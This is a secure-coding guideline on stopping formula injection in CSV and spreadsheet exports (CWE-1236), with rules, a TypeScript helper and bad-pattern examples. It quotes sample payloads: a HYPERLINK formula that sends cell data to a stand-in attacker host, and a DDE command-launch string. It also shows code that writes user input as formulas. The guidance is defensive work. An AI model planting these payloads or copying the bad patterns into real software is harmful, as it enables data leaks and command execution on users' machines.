# Category 48: CSV and Spreadsheet Exports Neutralise Formulas (CWE-1236)

**Bindings:** `safeExportCell`

A value that starts with `=`, `+`, `-`, `@`, a tab or a carriage return is run as a formula when the export is opened in Excel, LibreOffice or Google Sheets. A name like `=HYPERLINK("https://evil.example/?d="&A2,"Click")` or a DDE payload turns an admin's report into a phishing link or a data leak.

## Rules

- Every CSV, TSV, XLSX and Google Sheets export passes each cell through **one shared helper** that neutralises formulas. No export writes raw values.
- If a string cell starts with `=`, `+`, `-`, `@`, tab (`\t`) or carriage return (`\r`), prefix it with a single quote (`'`). Also check after leading whitespace and quote characters are trimmed.
- Apply it to **every** value that a user or an outside system could have influenced: names, addresses, notes, file names, imported data, values from integrations. Not just the "free text" columns.
- Keep real numbers and dates as typed numeric / date cells, not strings, so they aren't prefixed and stay usable. Negative numbers written as numbers are safe; `"-1+1"` written as a string is not.
- CSV: also quote every field and escape embedded quotes (`"` → `""`), so a comma or newline can't start a new cell.
- XLSX libraries (ExcelJS, SheetJS, openpyxl): write user values as string cells, never as `{ formula: ... }` / `cell.f`, and never set a value that starts with `=` without the prefix.
- Imports are the reverse risk: don't evaluate formulas from uploaded spreadsheets on the server; read cached values or reject formula cells.
- Test: set a name to `=1+1`, `+cmd|' /C calc'!A0`, `@SUM(1)` and `-2+3`, export, open the file, and check each shows as plain text.

## Correct pattern

```typescript
const FORMULA_START = /^[=+\-@\t\r]/;

export function safeExportCell(value: unknown): unknown {
  if (typeof value !== "string") return value;            // numbers and dates stay typed
  return FORMULA_START.test(value.trimStart()) ? `'${value}` : value;
}

sheet.addRow(rows.map((r) => [r.id, safeExportCell(r.name), safeExportCell(r.notes), r.amount]));
```

## Bad pattern

```typescript
csv += `${user.name},${user.email}\n`;                    // BAD: no quoting, no formula check
sheet.addRow([row.name, row.comment]);                    // BAD: "=HYPERLINK(...)" runs when opened
ws.getCell("A2").value = { formula: row.userInput };       // BAD: user data as a formula
```
